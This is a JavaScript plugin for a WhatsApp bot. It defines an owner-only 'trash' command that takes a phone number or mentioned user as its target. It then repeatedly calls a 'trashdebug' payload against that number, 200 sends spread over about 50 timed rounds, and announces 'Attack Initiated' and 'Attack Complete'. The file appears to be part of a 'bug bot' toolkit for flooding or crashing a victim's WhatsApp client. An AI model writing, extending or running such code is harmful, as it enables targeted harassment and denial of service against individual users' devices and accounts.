const { S } = require('../library/lib/style');

let eagleplug = async (m, { trashdebug, reply, text, isOwner, prefix, command, conn, sleep }) => {
    if (!isOwner) return reply(S('⛔ Access Denied', ['*Reason:* Owner only command.']));
    if (!text) return reply(S('⚠️ Trash Debug', [`*Usage:* ${prefix}${command} <number>`, `*Example:* ${prefix}${command} 254700000000`]));
    let client = m.mentionedJid?.[0] ? m.mentionedJid[0].split('@')[0] : m.quoted ? m.quoted.sender.split('@')[0] : text.replace(/[^0-9]/g, '');
    let isTarget = client + '@s.whatsapp.net';
    await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });
    await reply(S('⚡ Attack Initiated', [
        `*Sender:* ${m.pushName}`,
        `*Target:* +${client}`,
        `*Status:* ⏳ Processing...`,
    ]));
    for (let r = 0; r < 50; r++) {
        await trashdebug(isTarget);
        await sleep(5000);
        await trashdebug(isTarget);
        await trashdebug(isTarget);
        await sleep(5000);
        await trashdebug(isTarget);
    }
    await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });
    return reply(S('✅ Attack Complete', [
        `*Target:* +${client}`,
        `*Status:* ✅ Finished`,
    ]));
};

eagleplug.help = ['trash'];
eagleplug.tags = ['bug'];
eagleplug.command = ['trash'];
module.exports = eagleplug;
